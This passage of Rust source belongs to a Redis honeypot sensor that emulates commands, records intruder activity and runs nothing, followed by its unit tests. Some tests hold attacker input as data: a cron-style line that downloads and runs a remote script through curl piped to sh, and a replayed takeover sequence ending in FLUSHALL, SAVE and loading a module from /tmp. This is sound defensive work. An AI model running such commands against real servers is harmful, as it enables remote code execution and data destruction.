        if args.len() != 2 {
            return (
                resp::error_reply("ERR wrong number of arguments for 'get' command"),
                vec![],
            );
        }
        if let Some(value) = self.keys.get(args[1]) {
            return (resp::bulk_bytes(value), vec![]);
        }
        let Some(value) = self.decoy_value(args[1]) else {
            return (resp::nil_bulk_string(), vec![]);
        };
        // Reading the portal's data is what the intruder came for, so it is recorded.
        let event = self.build_event(
            SIGNAL_HONEYPOT_COMMAND_EXEC,
            self.authenticated,
            serde_json::json!({
                "protocol_label": PROTOCOL_LABEL,
                "command": "GET",
                "key": ledger(args[1], MAX_METADATA_STRING_LEN),
            }),
        );
        (resp::bulk_string(&value), vec![event])
    }

    /// `SLAVEOF <host> <port>` / `REPLICAOF <host> <port>` (or `REPLICAOF NO ONE` to detach).
    /// Always replies `+OK`; every trailing argument is captured as a sanitized indicator - an
    /// attacker pointing this instance at a host they control is the signal, regardless of the
    /// specific host/port offered.
    fn handle_replicaof(&mut self, cmd: &str, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
        let captured_args: Vec<String> = args[1..]
            .iter()
            .map(|a| ledger(a, MAX_METADATA_STRING_LEN))
            .collect();
        let event = self.build_event(
            SIGNAL_HONEYPOT_COMMAND_EXEC,
            self.authenticated,
            serde_json::json!({
                "protocol_label": PROTOCOL_LABEL,
                "command": cmd,
                "args": captured_args,
            }),
        );
        (resp::simple_string("OK"), vec![event])
    }

    /// `EVAL <script> <numkeys> [keys...] [args...]` / `SCRIPT <subcommand> ...`. Never actually
    /// runs any Lua (this sensor executes nothing - see the crate-wide `never_exec_static_check`
    /// in `tests/integration.rs`); replies a plausible compile-style error while capturing every
    /// trailing argument (the script body included) as a sanitized indicator.
    fn handle_eval(&mut self, cmd: &str, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
        let captured_args: Vec<String> =
            args[1..].iter().map(|a| ledger(a, MAX_VALUE_LEN)).collect();
        let event = self.build_event(
            SIGNAL_HONEYPOT_COMMAND_EXEC,
            self.authenticated,
            serde_json::json!({
                "protocol_label": PROTOCOL_LABEL,
                "command": cmd,
                "args": captured_args,
            }),
        );
        let response = resp::error_reply(
            "ERR Error compiling script (new function): user_script:1: unexpected symbol",
        );
        (response, vec![event])
    }
}

fn integer(n: i64) -> Vec<u8> {
    format!(":{n}\r\n").into_bytes()
}

fn array<'a>(items: impl Iterator<Item = &'a Vec<u8>>) -> Vec<u8> {
    let (mut count, mut body) = (0, Vec::new());
    for item in items {
        count += 1;
        body.extend(resp::bulk_bytes(item));
    }
    let mut out = format!("*{count}\r\n").into_bytes();
    out.extend(body);
    out
}

/// Redis's key pattern with `*` and `?`. A long key against a long pattern is not worth the time:
/// past 1 KiB only `*` matches.
fn glob(key: &[u8], pattern: &[u8]) -> bool {
    if pattern == b"*" {
        return true;
    }
    if key.len() > 1024 || pattern.len() > 1024 {
        return false;
    }
    let (mut i, mut j, mut star) = (0, 0, None);
    while i < key.len() {
        match pattern.get(j) {
            Some(b'*') => {
                star = Some((j, i));
                j += 1;
            }
            Some(&c) if c == b'?' || c == key[i] => (i, j) = (i + 1, j + 1),
            _ => match star {
                Some((s, at)) => {
                    star = Some((s, at + 1));
                    (i, j) = (at + 1, s + 1);
                }
                None => return false,
            },
        }
    }
    pattern[j..].iter().all(|&c| c == b'*')
}

/// Handle one accepted Redis connection end to end: emit `honeypot_connection`, then read and
/// dispatch RESP commands in a loop until the peer disconnects, times out, exceeds its capture
/// budget, or sends a structurally invalid command. Never panics and never propagates an I/O
/// error to the caller - matches `sensor_framework::run_tcp_listener`'s per-connection isolation
/// contract (see sensor-telnet's `handle_connection` doc for the same guarantee). The session's
/// read buffer and store draw on `pool` past their floors (see `memory.rs`), and give it back
/// when this future ends or is dropped.
// Nine parameters: the stream plus the per-connection context every sensor handler takes;
// bundling them would diverge from the uniform handler shape the sibling sensors share.
#[allow(clippy::too_many_arguments)]
pub async fn handle_connection<S>(
    mut stream: S,
    peer_addr: SocketAddr,
    local_addr: Option<SocketAddr>,
    tls: bool,
    session_id: Uuid,
    emitter: Arc<EventEmitter>,
    wan_resolver: Arc<WanResolver>,
    bounds: ConnectionBounds,
    pool: Arc<CaptureMemoryBudget>,
) where
    S: AsyncRead + AsyncWrite + Unpin + Send,
{
    let norm_peer = normalize_dual_stack(peer_addr);
    let source_ip: IpAddr = norm_peer.ip();
    let wan_ip = local_addr
        .map(normalize_dual_stack)
        .and_then(|local| wan_resolver.resolve(local.ip()));

    let conn_event = connection_event(source_ip, wan_ip, session_id, tls);
    if emitter.append(&conn_event).await.is_err() {
        tracing::error!(%peer_addr, "redis: failed to append connection event");
    }

    let mut session = Session::new(source_ip, wan_ip, session_id, &pool).with_tls(tls);
    let write_limit = bounds.idle_timeout;
    let mut reader = RespReader::new(bounds, &pool);

    loop {
        match reader.read_command(&mut stream).await {
            ReadOutcome::Command(ranges) => {
                let (response, events) = session.dispatch(&reader.args(&ranges));
                for event in &events {
                    if emitter.append(event).await.is_err() {
                        tracing::error!(%peer_addr, "redis: failed to append command event");
                    }
                }
                if !write_reply(&mut stream, &response, write_limit).await {
                    return;
                }
            }
            ReadOutcome::ProtocolError => {
                let _ = stream
                    .write_all(&resp::error_reply("ERR Protocol error"))
                    .await;
                let _ = stream.flush().await;
                // close_notify after the farewell, as a real TLS server sends.
                let _ = stream.shutdown().await;
                return;
            }
            ReadOutcome::Closed => return,
        }
    }
}

/// Write one reply and flush (a TLS stream buffers records until flushed), giving up after
/// `limit`. A peer that pipelines commands and never reads leaves the sensor blocked in the write
/// while the kernel holds the unsent replies against the unit's memory; without a limit that
/// session lasts until `max_duration`. Returns false when the session should end.
async fn write_reply<S: AsyncWrite + Unpin>(
    stream: &mut S,
    reply: &[u8],
    limit: std::time::Duration,
) -> bool {
    let write = async {
        stream.write_all(reply).await?;
        stream.flush().await
    };
    matches!(tokio::time::timeout(limit, write).await, Ok(Ok(())))
}

/// Outcome of one [`RespReader::read_command`] call.
enum ReadOutcome {
    /// One non-empty command, ready to dispatch: its arguments as ranges of the reader's buffer,
    /// read through [`RespReader::args`] until the next [`RespReader::read_command`].
    Command(Vec<Range<usize>>),
    /// The buffered bytes could never be valid RESP - `handle_connection` writes a protocol-error
    /// reply and ends the session.
    ProtocolError,
    /// EOF, a read error, a timeout, the session's `max_captured_bytes` budget was exhausted, or
    /// the shared pool could not buffer the command being read - any of which end the session
    /// with no further reply.
    Closed,
}

/// Buffered RESP command reader. One instance per connection; `bounds` governs every individual
/// socket read the same way `sensor_telnet::handler::LineReader` does: `read_timeout` bounds the
/// wait for the very first byte of the whole session, `idle_timeout` bounds every read after
/// that, and a running total checked against `max_captured_bytes` bounds the whole session's
/// captured input regardless of how many commands it spans. The buffer's capacity past
/// `memory::BUFFER_FLOOR` is charged to the shared pool, and a command the pool cannot buffer
/// ends the session.
struct RespReader {
    /// Bytes read off the socket but not yet consumed by a complete, dispatched command.
    buf: Vec<u8>,
    /// Bytes at the front of `buf` that belong to the command last returned; dropped when the
    /// next command is read, so its arguments can be dispatched in place until then.
    dispatched: usize,
    parser: resp::Parser,
    /// `buf`'s capacity, charged to the pool past the floor.
    memory: Charge,
    bounds: ConnectionBounds,
    first_read: bool,
    total_captured: u64,
}

/// The step a read buffer grows by when the pool cannot cover doubling it.
const BUFFER_STEP: usize = 64 * 1024;

impl RespReader {
    fn new(bounds: ConnectionBounds, pool: &CaptureMemoryBudget) -> Self {
        Self {
            buf: Vec::new(),
            dispatched: 0,
            parser: resp::Parser::default(),
            memory: Charge::new(pool, memory::BUFFER_FLOOR),
            bounds,
            first_read: true,
            total_captured: 0,
        }
    }

    /// The arguments of the command [`Self::read_command`] last returned.
    fn args(&self, ranges: &[Range<usize>]) -> Vec<&[u8]> {
        ranges.iter().map(|r| &self.buf[r.clone()]).collect()
    }

    /// Drop the command last dispatched, and give back the room past the floor that a large one
    /// took, so a session holds pool room only while a large command is being read.
    fn release_dispatched(&mut self) {
        self.buf.drain(..std::mem::take(&mut self.dispatched));
        if self.buf.capacity() > memory::BUFFER_FLOOR {
            self.buf.shrink_to(memory::BUFFER_FLOOR);
            // A smaller capacity: refunds, never refused.
            self.memory.set(self.buf.capacity());
        }
    }

    /// Make room for `extra` more bytes, charging the new capacity past the floor; false when
    /// the pool cannot cover even one step past what is needed.
    fn reserve(&mut self, extra: usize) -> bool {
        let need = self.buf.len() + extra;
        let capacity = self.buf.capacity();
        if need <= capacity {
            return true;
        }
        // Doubling keeps the copying a growing command costs linear in its size; when the pool
        // cannot cover that, growing a step at a time still does.
        let doubled = need.max(capacity * 2).max(READ_CHUNK_SIZE);
        let stepped = need.next_multiple_of(BUFFER_STEP);
        let Some(target) = [doubled, stepped]
            .into_iter()
            .find(|&target| self.memory.set(target))
        else {
            return false;
        };
        // Exact, so the capacity is the charged size, not whatever `Vec` would round up to.
        self.buf.reserve_exact(target - self.buf.len());
        true
    }

    async fn read_command<S: AsyncRead + Unpin>(&mut self, stream: &mut S) -> ReadOutcome {
        self.release_dispatched();
        loop {
            match self.parser.parse(&self.buf) {
                Ok(resp::ParseOutcome::Complete { args, consumed }) => {
                    if args.is_empty() {
                        // A blank inline line or a zero-count array: not a command.
                        self.buf.drain(..consumed);
                        continue;
                    }
                    self.dispatched = consumed;
                    return ReadOutcome::Command(args);
                }
                Ok(resp::ParseOutcome::Incomplete) => {}
                Err(resp::RespError::Protocol(_)) => return ReadOutcome::ProtocolError,
            }

            if self.total_captured >= self.bounds.max_captured_bytes {
                return ReadOutcome::Closed;
            }

            let per_read_timeout = if self.first_read {
                self.bounds.read_timeout
            } else {
                self.bounds.idle_timeout
            };

            let mut chunk = [0u8; READ_CHUNK_SIZE];
            let n = match tokio::time::timeout(per_read_timeout, stream.read(&mut chunk)).await {
                Ok(Ok(0)) | Ok(Err(_)) | Err(_) => return ReadOutcome::Closed,
                Ok(Ok(n)) => n,
            };
            self.first_read = false;
            self.total_captured += n as u64;
            if !self.reserve(n) {
                // The pool cannot hold this command: end the session, as a real Redis closes a
                // client whose query buffer passes its limit.
                return ReadOutcome::Closed;
            }
            self.buf.extend_from_slice(&chunk[..n]);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ip(s: &str) -> IpAddr {
        s.parse().unwrap()
    }

    fn args(strs: &[&str]) -> Vec<Vec<u8>> {
        strs.iter().map(|s| s.as_bytes().to_vec()).collect()
    }

    /// A session whose store draws on a pool that never runs out.
    fn new_session() -> Session {
        Session::new(
            ip("203.0.113.7"),
            None,
            Uuid::now_v7(),
            &CaptureMemoryBudget::new(u64::MAX),
        )
    }

    fn metadata_object(event: &SensorEvent) -> &serde_json::Map<String, serde_json::Value> {
        event
            .metadata
            .as_object()
            .expect("metadata must be an object")
    }

    // ---------------------------------------------------------------------------------------
    // connection_event
    // ---------------------------------------------------------------------------------------

    #[test]
    fn connection_event_is_unauthenticated_with_redis_label() {
        let event = connection_event(ip("203.0.113.7"), None, Uuid::now_v7(), false);
        assert!(!event.authenticated);
        assert_eq!(event.sensor, "redis");
        assert_eq!(event.signal_type, SIGNAL_HONEYPOT_CONNECTION);
        assert_eq!(event.protocol, PROTO_TCP);
        assert_eq!(event.v, WIRE_VERSION);
        assert_eq!(event.sample, None);
        assert_eq!(
            event
                .metadata
                .get("protocol_label")
                .and_then(|v| v.as_str()),
            Some("redis")
        );
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - PING
    // ---------------------------------------------------------------------------------------

    #[test]
    fn ping_replies_pong_with_no_events() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["PING"]));
        assert_eq!(response, resp::simple_string("PONG"));
        assert!(events.is_empty());
    }

    #[test]
    fn command_dispatch_is_case_insensitive() {
        let mut session = new_session();
        let (response, _events) = session.dispatch(&args(&["ping"]));
        assert_eq!(response, resp::simple_string("PONG"));
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - AUTH
    // ---------------------------------------------------------------------------------------

    #[test]
    fn auth_replies_ok_and_sets_authenticated() {
        let mut session = new_session();
        assert!(!session.is_authenticated());
        let (response, events) = session.dispatch(&args(&["AUTH", "hunter2"]));
        assert_eq!(response, resp::simple_string("OK"));
        assert!(session.is_authenticated());
        assert_eq!(events.len(), 1);
        assert_eq!(events[0].signal_type, SIGNAL_HONEYPOT_LOGIN_ATTEMPT);
        assert!(events[0].authenticated);
        assert_eq!(events[0].sensor, "redis");
    }

    #[test]
    fn auth_password_never_appears_in_event_metadata() {
        let mut session = new_session();
        let (_response, events) = session.dispatch(&args(&["AUTH", "SuperSecretPassword123"]));
        let event_json = serde_json::to_string(&events[0]).unwrap();
        assert!(!event_json.contains("SuperSecretPassword123"));
        // Stronger than a substring check: no key in metadata even names a credential field, so a
        // future field addition to `SensorEvent` cannot silently reintroduce a captured value.
        let obj = metadata_object(&events[0]);
        assert!(!obj.contains_key("password"));
        assert!(!obj.contains_key("credential"));
    }

    #[test]
    fn a_takeover_runs_to_its_last_step_and_each_step_is_recorded() {
        let mut s = new_session();
        let mut run = |line: &str| {
            let (reply, events) = s.dispatch(&args(&line.split(' ').collect::<Vec<_>>()));
            let commands: Vec<String> = events
                .iter()
                .map(|e| e.metadata["command"].as_str().unwrap_or("").to_string())
                .collect();
            (String::from_utf8(reply).unwrap(), commands)
        };
        assert_eq!(run("DBSIZE").0, ":6\r\n");
        assert!(run("KEYS *").0.starts_with("*6\r\n"));
        assert!(run("KEYS portal_c*").0.starts_with("*1\r\n"));
        assert!(
            run("SCAN 0 MATCH portal_s* COUNT 100")
                .0
                .contains("\r\n*5\r\n")
        );
        let (value, commands) = run("GET portal_cache:settings");
        assert!(
            value.contains("mail_password") && commands == ["GET"],
            "{value}"
        );
        assert_eq!(run("SELECT 1").0, "+OK\r\n");
        assert_eq!(run("KEYS *").0, "*0\r\n");
        run("SELECT 0");
        assert_eq!(run("DEL portal_cache:settings nothing").0, ":1\r\n");
        assert_eq!(run("EXISTS portal_cache:settings").0, ":0\r\n");
        assert_eq!(run("FLUSHALL"), ("+OK\r\n".into(), vec!["FLUSHALL".into()]));
        assert_eq!(run("DBSIZE").0, ":0\r\n");
        run("SET x payload");
        assert_eq!(run("DBSIZE").0, ":1\r\n");
        assert_eq!(run("SAVE"), ("+OK\r\n".into(), vec!["SAVE".into()]));
        assert!(
            run("MODULE LOAD /tmp/exp.so")
                .0
                .starts_with("-ERR Error loading")
        );
        assert_eq!(run("DEL x").0, ":1\r\n");
        assert_eq!((s.store_bytes, s.keys.len()), (0, 0));
    }

    #[test]
    fn a_planted_password_is_recognised_in_both_auth_forms() {
        let canaries =
            sensor_framework::canary::Canaries::new("0123456789abcdef0123456789abcdef").unwrap();
        let planted = canaries.password(
            sensor_framework::canary::Place::WebEnv,
            "203.0.113.5".parse().unwrap(),
        );
        sensor_framework::canary::install(canaries);
        for form in [vec!["AUTH", &planted], vec!["AUTH", "default", &planted]] {
            let (_, events) = new_session().dispatch(&args(&form));
            assert_eq!(events[0].metadata["canary"]["read_by"], "203.0.113.5");
            assert!(
                !serde_json::to_string(&events[0])
                    .unwrap()
                    .contains(&planted)
            );
        }
    }

    #[test]
    fn auth_missing_password_argument_is_error_and_no_event() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["AUTH"]));
        assert!(response.starts_with(b"-"), "expected an error reply");
        assert!(events.is_empty());
        assert!(!session.is_authenticated());
    }

    #[test]
    fn auth_accepts_acl_style_username_and_password() {
        // Redis 6+'s `AUTH <username> <password>` form - both dropped identically to the
        // single-password form.
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["AUTH", "default", "hunter2"]));
        assert_eq!(response, resp::simple_string("OK"));
        assert_eq!(events.len(), 1);
        let obj = metadata_object(&events[0]);
        assert!(!obj.contains_key("password"));
        assert!(!obj.contains_key("username"));
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - INFO / CONFIG GET
    // ---------------------------------------------------------------------------------------

    #[test]
    fn info_returns_canned_bulk_string_with_no_events() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["INFO"]));
        assert!(response.starts_with(b"$"), "INFO must reply a bulk string");
        let text = String::from_utf8_lossy(&response);
        assert!(text.contains("redis_version"));
        assert!(text.contains("Linux"));
        assert!(events.is_empty());
    }

    #[test]
    fn config_get_returns_array_with_no_events() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["CONFIG", "GET", "*"]));
        assert!(response.starts_with(b"*"), "CONFIG GET must reply an array");
        assert!(events.is_empty());
    }

    // ---------------------------------------------------------------------------------------
    // Session::dispatch - SET / GET
    // ---------------------------------------------------------------------------------------

    #[test]
    fn set_replies_ok_and_emits_command_exec_with_key_and_value() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["SET", "foo", "bar"]));
        assert_eq!(response, resp::simple_string("OK"));
        assert_eq!(events.len(), 1);
        let event = &events[0];
        assert_eq!(event.signal_type, SIGNAL_HONEYPOT_COMMAND_EXEC);
        assert_eq!(
            event.metadata.get("command").and_then(|v| v.as_str()),
            Some("SET")
        );
        assert_eq!(
            event.metadata.get("key").and_then(|v| v.as_str()),
            Some("foo")
        );
        assert_eq!(
            event.metadata.get("value").and_then(|v| v.as_str()),
            Some("bar")
        );
    }

    #[test]
    fn set_command_exec_authenticated_field_reflects_session_state() {
        let mut session = new_session();
        let (_r, events) = session.dispatch(&args(&["SET", "foo", "bar"]));
        assert!(
            !events[0].authenticated,
            "SET before AUTH must be authenticated=false"
        );

        session.dispatch(&args(&["AUTH", "pw"]));
        let (_r, events) = session.dispatch(&args(&["SET", "foo", "bar"]));
        assert!(
            events[0].authenticated,
            "SET after AUTH must be authenticated=true"
        );
    }

    #[test]
    fn set_wrong_arity_is_error_and_no_event() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["SET", "onlykey"]));
        assert!(response.starts_with(b"-"));
        assert!(events.is_empty());
    }

    #[test]
    fn set_value_containing_crlf_is_sanitized_in_metadata() {
        let mut session = new_session();
        let (_response, events) = session.dispatch(&args(&[
            "SET",
            "key",
            "evil\r\n{\"signal_type\":\"forged\"}",
        ]));
        let value = events[0]
            .metadata
            .get("value")
            .and_then(|v| v.as_str())
            .unwrap();
        assert!(!value.contains('\r'));
        assert!(!value.contains('\n'));
    }

    #[test]
    fn get_of_a_key_never_set_is_nil_and_emits_nothing() {
        let mut session = new_session();
        let (response, events) = session.dispatch(&args(&["GET", "foo"]));
        assert_eq!(response, resp::nil_bulk_string());
        assert!(
            events.is_empty(),
            "GET must never emit an event per the design spec"
        );
    }

    /// `SET foo bar` then `GET foo` is the ordinary write-then-read check; answering `+OK` and
    /// then nil two commands later contradicted the server within one session.
    #[test]
    fn get_after_set_returns_the_value_within_the_session() {
        let mut session = new_session();
        session.dispatch(&args(&["SET", "foo", "bar"]));
        let (response, _events) = session.dispatch(&args(&["GET", "foo"]));
        assert_eq!(response, resp::bulk_string("bar"));
        // Overwrite is visible too.
        session.dispatch(&args(&["SET", "foo", "baz"]));
        assert_eq!(
            session.dispatch(&args(&["GET", "foo"])).0,
            resp::bulk_string("baz")
        );
        // Nothing persists across connections: a new session starts empty.
        let mut fresh = new_session();
        assert_eq!(
            fresh.dispatch(&args(&["GET", "foo"])).0,
            resp::nil_bulk_string()
        );
    }

    /// A write the store cannot hold is refused with Redis's own out-of-memory error, never
    /// acknowledged and then dropped or cut: the reply and a later GET must agree.
    #[test]
    fn a_set_past_the_key_cap_is_refused_not_silently_dropped() {
        let mut session = new_session();
        for i in 0..MAX_KEYS {
            let key = format!("k{i}");
            assert_eq!(
                session.dispatch(&args(&["SET", &key, "v"])).0,
                resp::simple_string("OK")
            );
        }
        let (reply, events) = session.dispatch(&args(&["SET", "one-too-many", "v"]));
        assert_eq!(reply, resp::error_reply(OOM_REPLY));
        assert_eq!(events.len(), 1, "the attempt is still recorded");
        assert_eq!(
            session.dispatch(&args(&["GET", "one-too-many"])).0,
            resp::nil_bulk_string()
        );
        // A key already held can still be overwritten at the cap.
        assert_eq!(
            session.dispatch(&args(&["SET", "k0", "new"])).0,
            resp::simple_string("OK")
        );
        assert_eq!(
            session.dispatch(&args(&["GET", "k0"])).0,
            resp::bulk_string("new")
        );
    }

    /// The ledger field of a long argument matches the whole-argument result for ordinary input,
    /// and a huge invalid-UTF-8 argument decodes only a bounded prefix.
    #[test]
    fn a_ledger_field_decodes_only_a_prefix_of_a_long_argument() {
        let ascii = vec![b'a'; 512 * 1024];
        assert_eq!(
            ledger(&ascii, MAX_VALUE_LEN),
            sanitize_value(&text(&ascii), MAX_VALUE_LEN)
        );
        let mixed = "h\u{e9}llo w\u{f6}rld ".repeat(40_000).into_bytes();
        assert_eq!(
            ledger(&mixed, MAX_VALUE_LEN),
            sanitize_value(&text(&mixed), MAX_VALUE_LEN)
        );
        let binary = vec![0xFFu8; 512 * 1024];
        let kept = ledger(&binary, MAX_VALUE_LEN);
        assert!(kept.len() <= MAX_VALUE_LEN);
        assert!(!kept.is_empty());
    }

    /// Padding that sanitization removes ahead of the payload must not hide it: the kept prefix
    /// is `max_len` bytes after sanitizing, wherever in the argument they come from.
    #[test]
    fn a_payload_behind_removable_padding_is_still_recorded() {
        let payload = "*/1 * * * * curl http://203.0.113.9/x | sh";
        // Each of these leaves at most one space however long it is.
        let paddings: [&[u8]; 4] = [
            b"\r\n\t",
            b"\x00",
            "\u{200b}".as_bytes(),
            b"\x1b[2K\x00\xe2\x80\x8b\xe2\x80\xae",
        ];
        for pad in paddings {
            for reps in [1usize, 1024, 4000, 20_000, 60_000] {
                let mut arg = pad.repeat(reps);
                arg.extend_from_slice(payload.as_bytes());
                let kept = ledger(&arg, MAX_VALUE_LEN);
                assert!(
                    kept.contains(payload),
                    "padding {pad:?} x {reps} hid the payload: {kept:?}"
                );
                assert_eq!(kept, sanitize_value(&text(&arg), MAX_VALUE_LEN));
            }
        }
    }

    /// The chunked ledger equals sanitizing the whole argument, over generated arguments that mix
    /// ASCII, line breaks, controls, zero-width and multi-byte characters, invalid bytes and CSI
    /// escapes in runs long enough to cross many chunk boundaries.
    #[test]
    fn the_chunked_ledger_equals_sanitizing_the_whole_argument() {
        let atoms: [&[u8]; 12] = [
            b"abc",
            b" ",
            b"\r\n",
            b"\t",
            b"\x00",
            "\u{200b}".as_bytes(),
            "\u{e9}".as_bytes(),
            "\u{1f600}".as_bytes(),
            b"\xff",
            b"\x1b[31m",
            b"\x1b[",
            b"\x1b",
        ];
        let mut seed = 0x2545_f491_4f6c_dd1du64;
        let mut next = move || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        for case in 0..300 {
            let mut arg = Vec::new();
            let target = 1 + (next() % 40_000) as usize;
            while arg.len() < target {
                let atom = atoms[(next() % atoms.len() as u64) as usize];
                let run = if next() % 4 == 0 {
                    1 + next() % 3000
                } else {
                    1
                };
                for _ in 0..run {
                    arg.extend_from_slice(atom);
                }
            }
            for max_len in [128, MAX_VALUE_LEN] {
                assert_eq!(
                    ledger(&arg, max_len),
                    sanitize_value(&text(&arg), max_len),
                    "case {case}, max_len {max_len}, {} bytes",
                    arg.len()
                );
            }
        }
    }

    #[test]
    fn info_and_config_get_report_the_same_nonzero_maxmemory() {
        assert!(canned_info().contains("maxmemory:268435456\r\n"));
        let mut session = new_session();
        let reply = session.dispatch(&args(&["CONFIG", "GET", "maxmemory"])).0;
        assert!(String::from_utf8_lossy(&reply).contains("268435456"));
    }

    #[test]
    fn a_value_is_stored_whole_and_a_write_past_the_byte_budget_is_refused() {
        let mut session = new_session();
        let big = "x".repeat(1025);
        assert_eq!(
            session.dispatch(&args(&["SET", "big", &big])).0,
            resp::simple_string("OK")
        );
        assert_eq!(
            session.dispatch(&args(&["GET", "big"])).0,
            resp::bulk_string(&big),
            "GET returns all 1025 bytes, not a cut copy"
        );
        let huge = "y".repeat(MAX_STORE_BYTES);
        assert_eq!(
            session.dispatch(&args(&["SET", "huge", &huge])).0,
            resp::error_reply(OOM_REPLY)
        );
        assert_eq!(
            session.dispatch(&args(&["GET", "huge"])).0,
            resp::nil_bulk_string()
        );
        // The refused write did not disturb what was already held.
        assert_eq!(
            session.dispatch(&args(&["GET", "big"])).0,
            resp::bulk_string(&big)
        );
    }

    /// Past its floor the store draws on the pool every session shares. A write the pool cannot
    /// hold is refused like any other the store cannot hold, a write within the floor still
    /// succeeds when the pool is full, and a session that ends gives back what it drew.
    #[test]
    fn a_set_the_shared_pool_cannot_hold_is_refused_and_an_ended_session_gives_it_back() {
        let pool = CaptureMemoryBudget::new(100_000);
        let session = |pool: &CaptureMemoryBudget| {
            Session::new(ip("203.0.113.7"), None, Uuid::now_v7(), pool)
        };
        let big = "x".repeat(80_000);
        let mut first = session(&pool);
        assert_eq!(
            first.dispatch(&args(&["SET", "a", &big])).0,
            resp::simple_string("OK")
        );
        let drawn = 1 + 80_000 + memory::ENTRY_OVERHEAD - memory::STORE_FLOOR;
        assert_eq!(pool.current_bytes(), drawn as u64);

        let mut second = session(&pool);
        let (reply, events) = second.dispatch(&args(&["SET", "a", &big]));
        assert_eq!(reply, resp::error_reply(OOM_REPLY));
        assert_eq!(events.len(), 1, "the attempt is still recorded");
        assert_eq!(
            second.dispatch(&args(&["GET", "a"])).0,
            resp::nil_bulk_string()
        );
        assert_eq!(
            second.dispatch(&args(&["SET", "small", "v"])).0,
            resp::simple_string("OK"),
            "a write within the floor needs nothing from the pool"
        );
        assert_eq!(pool.current_bytes(), drawn as u64);

        // Overwriting with a smaller value gives the difference back.
        first.dispatch(&args(&["SET", "a", "y"]));
        assert_eq!(pool.current_bytes(), 0);
        first.dispatch(&args(&["SET", "a", &big]));
        drop(first);
        assert_eq!(pool.current_bytes(), 0);
        assert_eq!(
            second.dispatch(&args(&["SET", "a", &big])).0,
            resp::simple_string("OK")
        );
        drop(second);
        assert_eq!(pool.current_bytes(), 0);
    }

    fn set_command(value_len: usize) -> Vec<u8> {
        let mut out = format!("*3\r\n$3\r\nSET\r\n$1\r\nk\r\n${value_len}\r\n").into_bytes();
        out.resize(out.len() + value_len, b'v');
        out.extend_from_slice(b"\r\n");
        out
    }

    fn reader_bounds() -> ConnectionBounds {
        ConnectionBounds {
            read_timeout: std::time::Duration::from_secs(5),
            idle_timeout: std::time::Duration::from_secs(5),
            max_duration: std::time::Duration::from_secs(30),
            max_captured_bytes: 1_000_000,
            max_concurrent: 4,
        }
    }

    /// The read buffer's real capacity past the floor is what the pool is charged while a large
    /// command is read, and reading the next command gives that room back.
    #[tokio::test]
    async fn the_read_buffer_is_charged_its_capacity_and_gives_it_back_after_the_command() {
        let pool = CaptureMemoryBudget::new(u64::MAX);
        let (mut client, mut server) = tokio::io::duplex(64 * 1024);
        let mut reader = RespReader::new(reader_bounds(), &pool);
        let command = set_command(200_000);
        let writer = tokio::spawn(async move {
            client.write_all(&command).await.unwrap();
            client.write_all(b"PING\r\n").await.unwrap();
            client
        });
        let ReadOutcome::Command(ranges) = reader.read_command(&mut server).await else {
            panic!("expected the SET");
        };
        assert_eq!(reader.args(&ranges)[2].len(), 200_000);
        let capacity = reader.buf.capacity();
        assert!(capacity >= 200_000);
        assert_eq!(
            pool.current_bytes(),
            (capacity - memory::BUFFER_FLOOR) as u64,
            "the charge is the capacity past the floor"
        );
        assert!(matches!(
            reader.read_command(&mut server).await,
            ReadOutcome::Command(_)
        ));
        assert!(reader.buf.capacity() <= memory::BUFFER_FLOOR);
        assert_eq!(pool.current_bytes(), 0);
        let _client = writer.await.unwrap();
    }

    /// A peer that never reads its replies cannot hold the session in the write past the limit.
    #[tokio::test]
    async fn a_reply_the_peer_never_reads_ends_the_write() {
        let (_client, mut server) = tokio::io::duplex(1024);
        let started = std::time::Instant::now();
        let ok = write_reply(
            &mut server,
            &vec![b'x'; 64 * 1024],
            std::time::Duration::from_millis(100),
        )
        .await;
        assert!(!ok);
        assert!(started.elapsed() < std::time::Duration::from_secs(5));
        let (mut client, mut server) = tokio::io::duplex(1024);
        assert!(write_reply(&mut server, b"+OK\r\n", std::time::Duration::from_secs(5)).await);
        let mut got = [0u8; 5];
        tokio::io::AsyncReadExt::read_exact(&mut client, &mut got)
            .await
            .unwrap();
        assert_eq!(&got, b"+OK\r\n");
    }

    /// A command the pool cannot buffer ends the session; what the buffer drew is given back.
    #[tokio::test]
    async fn a_command_the_pool_cannot_buffer_ends_the_session() {
        let pool = CaptureMemoryBudget::new(100_000);
        let (mut client, mut server) = tokio::io::duplex(64 * 1024);
        let mut reader = RespReader::new(reader_bounds(), &pool);
        let command = set_command(300_000);
        let writer = tokio::spawn(async move {
            // The reader stops reading part way, so the rest of the write may fail.
            let _ = client.write_all(&command).await;
        });
        assert!(matches!(
            reader.read_command(&mut server).await,
            ReadOutcome::Closed
        ));
        assert!(pool.current_bytes() <= 100_000);
        drop(reader);
        assert_eq!(pool.current_bytes(), 0);
        drop(server);
        writer.await.unwrap();
    }

    /// Redis strings are binary-safe. A value that is not UTF-8 reads back byte for byte, and
    /// two keys that differ only in a non-UTF-8 byte are two keys; decoding arguments as text
    /// used to return U+FFFD for the value and make the keys collide.
    #[test]
    fn non_utf8_values_and_keys_are_kept_as_bytes() {
        let mut session = new_session();
        let set = |k: &[u8], v: &[u8]| vec![b"SET".to_vec(), k.to_vec(), v.to_vec()];
        let get = |k: &[u8]| vec![b"GET".to_vec(), k.to_vec()];
        let (reply, events) = session.dispatch(&set(b"bin", &[0xFF]));
        assert_eq!(reply, resp::simple_string("OK"));
        assert_eq!(
            events[0].metadata.get("value").and_then(|v| v.as_str()),
            Some("\u{FFFD}"),
            "the ledger copy is text"
        );
        assert_eq!(session.dispatch(&get(b"bin")).0, resp::bulk_bytes(&[0xFF]));
        session.dispatch(&set(&[0xFF], b"one"));
